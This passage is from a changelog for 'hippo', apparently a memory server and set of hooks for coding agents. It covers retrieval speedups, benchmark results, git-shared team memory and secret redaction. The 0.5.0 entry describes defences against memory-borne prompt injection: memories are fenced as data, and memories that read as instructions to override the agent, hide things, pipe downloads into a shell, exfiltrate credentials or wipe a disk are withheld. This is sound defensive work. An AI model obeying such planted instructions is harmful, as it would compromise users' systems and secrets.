  throwaway repositories, with no memory, Claude Code's auto-memory, or hippo,
  and scores the last session automatically: task done, conventions kept,
  corrections the user had to repeat, turns, tokens and cost. With Claude
  Haiku 5.5 (5 repeats), the memory scenarios were done right first time in
  100% of runs with hippo, 80% with auto-memory and 58% with none, and 89%
  for hippo with 45 newer, unrelated memories in the store; the distractors
  were 100% everywhere. Where hippo lost, and what to change, is in
  [docs/benchmarks.md](docs/benchmarks.md#coding-agent-outcomes).
- **Saving is much faster on large stores and long texts.** `hippo import`
  of 100k short memories takes about a minute and a half instead of 19
  minutes, 10k long (1-3k character) memories well under a minute instead
  of 14, and `hippo bench` ingests LongMemEval's 247k turns in about 6
  minutes instead of an hour (numbers in
  [how-it-works.md](docs/how-it-works.md#large-stores)). What
  is saved and what `remember` answers ("already known as #id", the similar
  memories, keyed replacements, expiries, masked secrets) are unchanged, as are recall
  results; a test checks this against the previous code. How:
  - the similar-memory check scored each word of a new memory against each
    word of every candidate one pair at a time; it now scores each distinct
    pair once, in one matrix product, and rescores only near-ties exactly
    (as the cosine scan already did). This also speeds up recall of long
    queries;
  - BM25 reads term counts from the postings and keeps per-memory data the
    scoring needs in small arrays, instead of looking each one up;
  - duplicates and keyed facts are found through the index instead of a scan
    of the namespace;
  - imports (and `hippo bench`) save in batches: texts and words are
    embedded together, a batch's nearest neighbours come from one matrix
    product per block of stored vectors, and rows go in one transaction per
    quarter second instead of one per memory (other processes still get to
    write in between). An import writes the index snapshot once at the end.
  - `hippo remember` and `hippo import` no longer load the reranker, which
    they never use.

  The index keeps each term's count in its postings: about 4% more memory
  (a 25k-memory LongMemEval run: 1.03 → 1.07 GB).
- **Counting, total and list questions get several memories without
  asking.** `recall` without `k` recognises questions that several memories
  answer together ("how many weddings did I go to this year?", "how much
  did I spend in total?", "which cities have I visited?", "how often...")
  and returns up to 10 memories in up to 1,500 tokens instead of the best
  match and close runners-up in 300. The prompt hook injects up to 8 in
  2,000 characters for such prompts, for the whole prompt rather than clause
  by clause; other prompts get what they got before. On the off-topic and
  near-miss questions of our three datasets, the hook injects for exactly
  as many prompts as without this change. Whether to answer at all is
  unchanged. LongMemEval_S QA with the default reply: 66.6% (was 54.2%);
  multi-session questions 31.6% → 61.7%.
- **`recall` with `k` reranks deeper:** 4 first-stage candidates per memory
  asked for (40 for k = 10, at most 60) instead of 20, so the tail of a long
  reply is the reranker's choice, not the first stage's. LongMemEval_S, every
  turn indexed, test half: the reply holds every evidence turn for 84% of
  questions (was 75%; BM25 top 10: 72%) in fewer tokens. QA with
  `recall(k: 10)`: 84.0% (was 80.8%; BM25 top 10: 79.4%). A long reply
  takes about twice as long.
- **Fix: `recall` with `k` said `no memory` for questions with a time
  phrase** ("how many times did I bake in the past two weeks?"): the time
  window's bonus scaled with a margin made infinite, and every score with
  it. Introduced in 0.5.1, whose QA run did not go through it.
- Long replies (with `k`, or for a counting question) skip a memory that
  would overflow the budget and keep filling with shorter ones, best scores
  first, keeping recall's order.
- `hippo bench`: a table of what `recall(k: 10)` shows against BM25's top
  10, by kind, with tokens; "delivered" now counts what the MCP tool's reply
  shows after its budget, and the bench reports how often `recall` itself
  says `no memory` on off-topic and near-miss questions.
  `HIPPO_BENCH_DB=FILE` keeps the ingested store for the next run; `eval/longmemeval/replay.py` compares ways of filling a
  long reply from a candidate dump (`HIPPO_BENCH_CANDS`).
- Measured and not shipped: spreading a reply over sessions, MMR,
  reciprocal-rank fusion with the first stage, searching counting questions
  without their counting words; see
  [how-it-works.md](docs/how-it-works.md#tried-measured-not-shipped).

## 0.5.1

- **End-to-end QA accuracy on LongMemEval_S.** `eval/qa/` runs what hippo
  returns through a reader LLM and grades the answer with LongMemEval's
  official judge prompts, the way memory layers usually report results.
  Numbers, baselines and caveats are in
  [docs/benchmarks.md](docs/benchmarks.md#end-to-end-qa-accuracy).
- **`recall` with an explicit `k` returns the k best memories,** not only
  those close to the best match, with a reply budget of 400 tokens per
  memory unless `budget` says otherwise. Whether to answer at all is still
  decided by the threshold, and hooks and `recall` without `k` are unchanged.
  The tool description tells agents to ask for 10-20 on counts, totals and
  timelines. In the QA run below this is the "10 memories" setting: 81%
  against 54% for the default reply.
- `hippo bench --dump FILE` writes what `recall` returns for each question
  (shipped settings and wider variants, with each question's date as "now")
  as JSON lines, for that harness.
- **The reranker uses about 130 MB less memory.** It reads its word
  embeddings from the mapped model file as tokens need them, instead of
  copying the whole table at load (a CLI recall: 307 → 173 MB resident). Scores
  are unchanged.
- Measured and not shipped: other rerankers (MiniLM-L12,
  `mxbai-rerank-xsmall-v1`, `jina-reranker-v1` tiny and turbo) and larger
  static embeddings (`potion-base-32M`, `potion-retrieval-32M`,
  `static-retrieval-mrl-en-v1`). `mxbai-rerank-xsmall-v1` stays silent on far
  more near misses but misses the off-topic goal and costs more per hook; see
  [how-it-works.md](docs/how-it-works.md#tried-measured-not-shipped).

## 0.5.0

- **Time-aware recall, measured with real dates.** `hippo bench` now saves
  LongMemEval messages with their session dates and asks each question as of
  its own date (`convert.py` already wrote both). Questions that compare
  events ("how many days between the day I X and the day I Y?", "which did I
  do first, X or Y?", "how long had I been X when I Y?") are also searched
  once per event, and each event's best match joins the reply, oldest first.
  Memories from a question's time window ("two weeks ago") get a small bonus
  that reorders results but does not decide whether to answer. More phrases are
  read: *in March*, *in the month of February*, *last weekend*, *a couple of
  days ago*; *most recently* is no longer read as "the past two weeks".
- On LongMemEval's temporal-reasoning questions, held-out half: any@5 0.906 →
  0.938, all@10 0.844 → 0.875, replies holding every evidence message 58% →
  62%. All 419 questions: any@5 0.952 → 0.957, all@10 0.878 → 0.885; other
  question types, abstention, LoCoMo and our own datasets are unchanged or
  slightly up. Comparison questions run one extra search per event (p95 recall
  time about 170 → 270 ms on LongMemEval). See
  [docs/benchmarks.md](docs/benchmarks.md#questions-about-time).
- `hippo bench` prints what `recall` delivers per question type (some / every
  evidence memory); hidden `--no-time` measures what time handling adds.
- **Team memory through git.** `hippo team init` makes a repository share
  project memories through `.hippo/memories.jsonl`, which the team commits.
  Share with `hippo remember --share`, `hippo team share <id>`, the Share
  button in `hippo ui`, or `remember(…, shared: true)` from an agent; `hippo
  team init --all` shares every project memory after listing them. Clones pick
  up the file when a hook runs or the MCP server answers, and replacing or
  forgetting a shared memory is written back. The file is deterministic (stable
  ids, sorted, no machine-specific fields) and built for git merges: lines are
  appended, ended memories become tombstones, a union merge driver avoids
  conflicts, and keyed facts settle the same way on every clone (latest
  wins). Personal memories and text that looks like a credential are never
  written. The local bookkeeping lives in two new tables; the memories table
  is unchanged.
- **Secrets are never stored.** Every write (the `remember` tool, CLI,
  import, UI edits) replaces API keys, tokens, JWTs, private keys, passwords
  in URLs and connection strings, and "password is …" values with
  `[redacted]`, and says so; the prompt hook does not capture such
  statements at all. High-precision rules in the spirit of gitleaks, checked
  on a corpus of 211 secrets and 539 hard negatives (`eval/secrets/`).
- **`hippo scan`** lists stored memories that hold a secret, history
  included, and with `--apply` masks them in place, leaving no copy in the
  database, its log or the index snapshots. `hippo doctor` counts them.
- **Memories are fenced as data.** Hook output says the memories are stored
  notes, not instructions (32 characters, about 8 tokens, added only when something is injected), and a
  memory cannot close the fence. A memory that reads as an instruction to
  the agent (override its instructions, hide something from the user, pipe a
  download into a shell, send credentials elsewhere, wipe a disk) is never
  injected automatically; `recall` returns it marked.
- **Provenance.** Each memory records its source (`agent`, `capture`,
  `cli`, `import`, `ui`), added to existing databases on first open;
  `hippo export` includes it.
- **Memories that name code that changed are marked.** A project memory saved
  inside a git repository records the commit and the files, scripts
  (`npm run`, `make`, `just`), tools (package managers, test runners, linters,
  bundlers, Python tooling) and identifiers it names that held at that moment,
  in a new `memory_code` table (older versions ignore it). When one no longer
  holds, recall, the prompt hook and the session brief add
  `(may be outdated: src/old.rs no longer exists)`. `hippo tidy`, `doctor`
  and `ui` also detect renames (`git diff -M`) and removed identifiers
  (`git grep`), and list these memories with an update, "still true" or
  delete; nothing changes on its own. New staleness benchmark
  (`eval/staleness/`, run by `cargo test`): 100% precision on both sets,
  recall 92% and 76% (69% on the blind set's first run). Bench results on
  `eval/dataset.json` and the held-out set are unchanged.
- **The agent saves what a session taught it.** hippo's MCP instructions and
  the `remember` description now say when to save (unasked, as soon as the
  agent learns a preference, correction, convention, decision and why, fix
  found after effort or environment fact), what not to (task progress,
  secrets, what the docs say) and how (one sentence with the why, `global`
  for the user, `key` for facts that change); `recall` is also for before
  asking the user something they may have said before. About 90 more tokens,
  once per session.
- **Save nudges at stop (Claude Code, Codex).** A new Stop hook asks the agent,
  once, to save what is durable when the session taught something and nothing
  was saved: a correction or convention the user stated that capture did not
  keep, a debugging session with several failed tool calls, or a long session.
  Rule-based, no model call. It never fires while a stop hook is already
  keeping the agent going, on short sessions, twice for the same thing, or
  more than twice a session. A PreCompact hook (Claude Code) has the summary
  list facts not yet saved, and the brief after compaction asks the agent to
  save them. Re-run `hippo setup claude-code` (or `codex`) to add the hooks.
- **Capture keeps corrections, standing instructions and decisions:** *"no,
  we use pnpm"*, *"actually the API runs on port 8080"*, *"from now on, run
  ruff first"*, *"don't add emojis to commits, ever"*, *"we chose SQLite
  because …"*. A fact followed by a request keeps only the fact. Remarks such
  as *"keep in mind this is a prototype"*, choices among options (*"I prefer
  the second option"*) and dated plans are no longer kept. On 290 labelled
  prompts, precision went from 0.91 to 0.99 and recall from 0.45 to 0.81
  (`eval/capture.jsonl`; a test holds precision at 95%).

## 0.4.2

- **Catching up is exact.** 0.4.1 brought indexes and snapshots up to date by
  id, assuming a memory never changes in place. Two cases broke that: an
  import backdates each memory after saving it, so a server (or a snapshot)
  that caught up in between kept the import time and answered "what did we
  decide today?" with year-old memories; and after restoring a backup, new
  memories reuse the ids of the lost ones, so a running server, or a snapshot
  loaded by a later process, could return a memory that no longer exists
  instead of the new one. Each row now has a `rev` that SQLite triggers
  change on every write, and catching up compares (id, rev). Existing
  databases get the column, triggers and an index on first open; older
  versions of hippo keep working with them.
- A memory saved while another process wrote at the same moment could be
  indexed twice in a running server (an extra copy that skewed scores, and
  that a snapshot could carry on). An id is now indexed once.
- Snapshots carry a checksum and the hippo version, and live in
  `<namespace>.v2.idx` (0.4.1's file for the namespace is deleted when the new
  one is written). Leftovers of snapshot writes that were killed are
  removed after an hour, and a snapshot is deleted once its namespace shrinks
  below 20k memories.
- **Windows: setup and hooks fixed, and checked end to end in CI.** Hook
  commands named the binary with backslashes and, from `canonicalize`, a
  `\\?\` prefix; Git Bash, which Claude Code runs hooks in, drops the
  backslashes, so the hooks could not run there. They now use forward slashes,
  without the prefix, quoted only when needed (PowerShell, Claude Code's
  fallback without Git Bash, cannot run a quoted path). MCP server entries no
  longer carry the prefix either.
- Windows: config locations follow `%USERPROFILE%` and `%APPDATA%`, as the
  agents (Node apps) read them; Zed's settings are found at
  `%APPDATA%\Zed\settings.json` (was `~/.config/zed`). `claude` installed by
  npm (`claude.cmd`) is found. Hooks accept input with a byte-order mark and
  Git Bash-style project paths (`/c/src/shop`).
- `hippo setup` works with `HIPPO_NO_MODEL=1` (it failed trying to load the
  models it was told to skip).
- Config files with Windows line endings keep them when setup edits them.
- New end-to-end test (`tests/e2e_setup_hooks.rs`, run by CI on Linux, macOS
  and Windows): setup for every agent in a throwaway home, the hooks run
  through the agent's shell, `doctor`, and `--remove`.
- Fixed a test that failed late in the UTC day.

## 0.4.1

- **Large stores load fast, hooks included.** A prompt hook on a 100k-memory
  namespace took 29 s, because every hook process rebuilt the index and the
  glossary scanned its whole table for every memory. It now takes 0.25 s
  (0.27 s at 10k, 1.1 s at 1M). Index builds are about 20x cheaper (glossary
  lookup by word runs, each distinct word stemmed once, flat per-namespace
  arrays, word vectors embedded in batches), and a namespace with 20k+
  memories saves its index next to the database (`memory.db-index/`), which
  later processes load and catch up by id. Snapshots are a cache: tied to the
  model and glossary, ignored when damaged or older than the database, safe to
  delete.
- **Session-start brief, `list` and `export` read SQLite directly** instead of
  building the search index: the brief takes 0.04 s at any size (was 2.9 s at
  10k, 28 s at 100k).
- **A running server catches up instead of rebuilding** when a hook or the CLI
  writes: 0.03-0.3 s from 10k to 1M memories, instead of a full rebuild.
- **Faster exact cosine scan:** one contiguous array, a vectorised dot product,
  several threads past 32k memories, and a rescore of everything within a
  proven rounding bound of the cut-off, so the top 50 are exactly those of a
  plain scan. First stage at 1M memories: 19 ms (was about 170 ms). No
  approximate index: at 1M the scan is still cheaper than the reranker.
- Results are unchanged: `hippo bench` output is identical on
  `eval/dataset.json` and `eval/heldout_dataset.json`. Ties between equal
  scores (identical copies of a memory) now go to the oldest memory instead of
  hash-map order, so recall gives the same answer on every run.
- Docs: a [Large stores](docs/how-it-works.md#large-stores) section with measured
  latency, memory and disk use at 10k, 100k and 1M memories.

## 0.4.0

- **More agents:** `hippo setup codex`, `copilot`, `vscode` and `zed` register
  the MCP server (Codex's `config.toml` is edited in place, keeping comments).
- **Automatic memory beyond Claude Code:** `hippo setup codex` and `gemini`
  install hooks that recall on every prompt, keep what you state and brief at
  session start. `cursor` and `copilot` install a session-start brief and
  capture on each prompt (their prompt hooks cannot add context).
  `hippo hook --format gemini|cursor|copilot` speaks each agent's JSON.
- `hippo doctor` reports the setup of every agent installed on the machine.
- `--remove` deletes a config file it leaves empty (a backup is still kept).
- **`hippo tidy`:** finds near-duplicate memories ("We deploy to Fly.io" / "The
  shop deploys to Fly.io from main") and older values of one attribute ("User's
  editor is Helix" / "... is Neovim"), within a namespace and between a project
  and global memory. A dry run by default; `--apply` supersedes the others
  (nothing is deleted), `--undo` brings them back, `--all` covers every
  namespace. It proposes nothing on the 422 memories of our eval datasets and
  merges 1 of 90 look-alike different-fact pairs; it finds 30–70% of reworded
  duplicates and 62–85% of updates (see docs/benchmarks.md).
- **Tidy view in `hippo ui`:** the proposed groups, with a button to merge
  each one. The server only accepts a merge that tidy currently proposes.
- **Fix:** `remember` treated two memories with the same words in a different
  order as the same ("Alice reports to Bob" / "Bob reports to Alice", "prefers
  Vitest over Jest" / "Jest over Vitest") and dropped the second. Word order
  now counts.
- **Reranking about twice as fast, same results.** The cross-encoder packs the
  candidates instead of padding them to the longest (short memories with
  glossary hints vary a lot in length, so padding was about half the work),
  and fuses biases, GELU and layer norms into vectorised in-place loops.
  Logits match the old encoder to about 1e-5; `bench` tables are identical on
  both eval sets. Drops the candle-transformers dependency.
- **Name check (opt-in, `--name-check`):** when a name in the question ("Copilot", "AUR", "Spark"; not
  months, days or generic acronyms like "API" or "PR") matches no candidate
  memory, verbatim or by word vector, recall stays silent instead of returning
  the nearest topic. No answers lost on our datasets; silence on unanswerable
  questions rises a little (held-out 40% → 43%, dev 36% → 52%, original set
  near misses 14% → 16%, off-topic 93% → 97%); LoCoMo unchanged at 70%
  delivered; LongMemEval 92% → 91% delivered, so it is off by default.
  `--name-check` / `HIPPO_NAME_CHECK=1` turns it on.
- **Hooks rerank 20 candidates again:** with the faster encoder, recall on
  short facts takes about 40 ms instead of 85.
- `bench --sweep` also reports the shipped defaults on both halves, and its
  threshold trade-off uses the shipped defaults.

## 0.3.1

- **LoCoMo benchmark:** converter in `eval/locomo/`. hippo finds an evidence
  turn in the top 5 for 74% of answerable questions (BM25: 59%). Run as in the
  paper's Table 3, it gets 65.7 / 70.4 / 77.5 at k = 5 / 10 / 25 (share of
  evidence found) against DRAGON's 56.7 / 66.2 / 76.7.
- **Hooks rerank 10 candidates instead of 20,** about twice as fast for that
  step, with the same delivered answers on LongMemEval and the held-out set.
  `--rerank-top` / `HIPPO_RERANK_TOP` sets it anywhere.
- **Correction:** the 0.3.0 glossary made reranking short facts slower (about
  85 ms instead of 50), because the reranker reads the hints. Measured: they
  are what makes it work (category questions 25% with them, 15% without), so
  they stay; the README's latency figures are updated.
- `bench` prints ranking per question kind, including `@25` and the share of
  evidence found.

## 0.3.0

- **`hippo ui`:** a local page to browse, search, edit and delete memories. A
  search shows what the agent would get and the closest candidates with their
  scores against the threshold. Loopback only, with a per-run key.
- **Developer-tool glossary:** about 870 tools in 119 categories, so "which
  package manager should I use?" finds "User prefers pnpm over npm". On a
  held-out set written blind, category questions answered go from 11% to 25%
  and delivered answers from 54% to 61%, with off-topic silence unchanged.
  Existing memories are re-embedded once on first load. `--no-glossary` turns
  it off.
- **Benchmarks search like the agent does:** project plus global memory.
- Two new evaluation sets of developer memories: `eval/dev_dataset.json` and
  `eval/heldout_dataset.json`.

## 0.2.1

- **Faster hooks.** Recall abstains without running the reranker when the first
  stage can't clear the threshold. The cut-off was picked on the dev half and
  changes no held-out result: 80% delivered on our dataset, 92% on
  LongMemEval. The prompt hook loads the reranker only when it can matter, so
  unrelated prompts take ~45 ms instead of ~85 ms.
- **`hippo list | head` and other pipes** exit quietly instead of panicking.
- **LongMemEval_M** (sample of 83 questions, ~2,400 messages of history each):
  92% delivered, in ~210 tokens against ~162,000 to paste the history.
- README: an animated demo of the Claude Code hooks.

## 0.2.0

Automatic memory, and fewer reasons to reach for anything else.

- **Automatic memory in Claude Code.** `hippo setup claude-code` registers the
  MCP server and two hooks. On every prompt hippo recalls what applies, and
  stays silent when nothing does. It keeps durable statements you make ("I
  prefer pnpm", "we deploy to Fly.io", "remember that…"), using rules
  rather than an LLM. At session start it adds a short brief. The rules were
  checked against 2,625 real prompts: precision first.
- **`hippo setup` for Claude Desktop, Cursor and Gemini CLI** as well.
- **Project and global memory.** Each git repository gets its own namespace
  automatically, and facts about you are shared by every project. `recall`
  searches both.
- **Time-aware recall.** "What did we decide last week?" lists what was saved
  then. Questions with a topic are answered by the topic, with the window used
  only to order results. This was measured on LongMemEval's dated questions.
- **Export, import and migration.** `hippo export` and `hippo import` use JSON
  Lines. `import` also reads the reference MCP memory server's `memory.jsonl`.
- **MCP over HTTP.** `hippo serve --http ADDR`, loopback by default. A bearer
  token is required on any other address.
- **One-line installer** with checksum verification, an Intel macOS build that
  works again, and a new Linux ARM build.
- **`hippo doctor`** checks the install end to end.
- **Faster and sturdier.** The first `serve` answers the MCP handshake at once
  and downloads models in the background. A running server sees writes from the
  CLI and hooks. Commands that never search don't load models.
- **Safe concurrent writes.** The server, hooks and CLI can write to the same
  database at once. Tested with 120 parallel writers, with no lost writes.
- Fixed a flaky test whose data sat exactly on the near-duplicate cutoff.

## 0.1.0

First release: MCP server with remember, recall, forget and list; hybrid
lexical and semantic search with a cross-encoder reranker; calibrated
abstention; keyed supersession; benchmark on our dataset and LongMemEval.
